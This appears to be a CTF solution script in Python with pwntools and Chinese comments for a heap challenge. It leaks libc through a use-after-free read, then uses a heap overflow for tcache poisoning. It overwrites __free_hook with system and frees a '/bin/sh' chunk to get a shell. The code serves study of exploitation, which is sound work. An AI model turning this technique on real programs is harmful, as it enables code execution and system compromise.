#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Part 2: heap_store 题解 —— 路径 B：堆溢出（Vuln 1）版 exploit

与 exp.py（UAF 版）形成对比：本脚本用 edit() 的堆溢出（而非 UAF 篡改）
完成 tcache poisoning，证明题目两处漏洞各自独立可导致控制流劫持。

利用链：
  1) unsorted bin 泄露 libc（与 exp.py 相同，借 UAF 的 show 读取）
  2) 堆溢出：edit(0, 0x28, ...) 越界写，覆盖相邻已释放 chunk 的 tcache next 指针
  3) tcache poisoning -> 分配到 __free_hook -> 写 system -> free("/bin/sh") 拿 shell

注意：tcache 投毒需保证对应 bin 的 count >= 2，否则弹出一次后 count 归零、
第二次 malloc 不再走 tcache。因此这里先 free 两个 0x20 chunk 再溢出投毒。
"""

import os

from pwn import *

context.log_level = "info"
context.arch = "amd64"

LIBC_PATH = "./libc/libc.so.6" if os.path.exists("./libc/libc.so.6") \
            else "/lib/x86_64-linux-gnu/libc.so.6"
UNSORTED_HEAD_OFFSET = 0x1ECBE0  # glibc 2.31: main_arena(0x1ecb80) + 0x60


def add(idx, size):
    p.sendlineafter(b"> ", b"1")
    p.sendlineafter(b"index: ", str(idx).encode())
    p.sendlineafter(b"size: ", str(size).encode())


def edit(idx, size, data):
    p.sendlineafter(b"> ", b"2")
    p.sendlineafter(b"index: ", str(idx).encode())
    p.sendlineafter(b"size: ", str(size).encode())
    p.sendafter(b"data: ", data)


def dele(idx):
    p.sendlineafter(b"> ", b"3")
    p.sendlineafter(b"index: ", str(idx).encode())


def show(idx, n=None):
    p.sendlineafter(b"> ", b"4")
    p.sendlineafter(b"index: ", str(idx).encode())
    return p.recv(n) if n is not None else p.recvuntil(b"\n")


def main():
    libc = ELF(LIBC_PATH)

    # Step 1: leak libc
    add(0, 0x500)
    add(1, 0x20)
    dele(0)
    leak = u64(show(0, 8).ljust(8, b"\x00"))
    libc_base = leak - UNSORTED_HEAD_OFFSET
    free_hook = libc_base + libc.symbols["__free_hook"]
    system = libc_base + libc.symbols["system"]
    log.info("leak       = %#x", leak)
    log.info("libc_base  = %#x", libc_base)
    log.info("__free_hook = %#x", free_hook)
    log.info("system     = %#x", system)

    # Step 2: 堆溢出 -> tcache poisoning
    #   chunk 布局(0x18 -> 0x20 chunk)：A(low) B C(high)，B/C 相邻
    add(2, 0x18)      # A
    add(3, 0x18)      # B
    add(4, 0x18)      # C
    dele(4)           # free C -> tcache[0x20]: C
    dele(3)           # free B -> tcache[0x20]: B -> C (count=2)
    # 溢出 A：A数据(0x18) + B.size(0x21) + B.next(free_hook)
    edit(2, 0x28, b"A" * 0x18 + p64(0x21) + p64(free_hook))

    # Step 3: 取出伪 chunk -> 写 __free_hook
    add(5, 0x18)      # 取出 B
    add(6, 0x18)      # 取出 __free_hook 处的伪 chunk
    edit(6, 8, p64(system))

    # Step 4: 触发
    add(7, 0x20)
    edit(7, 8, b"/bin/sh\x00")
    dele(7)           # free -> __free_hook("/bin/sh") == system("/bin/sh")

    p.interactive()


if __name__ == "__main__":
    p = process("./challenge")
    main()
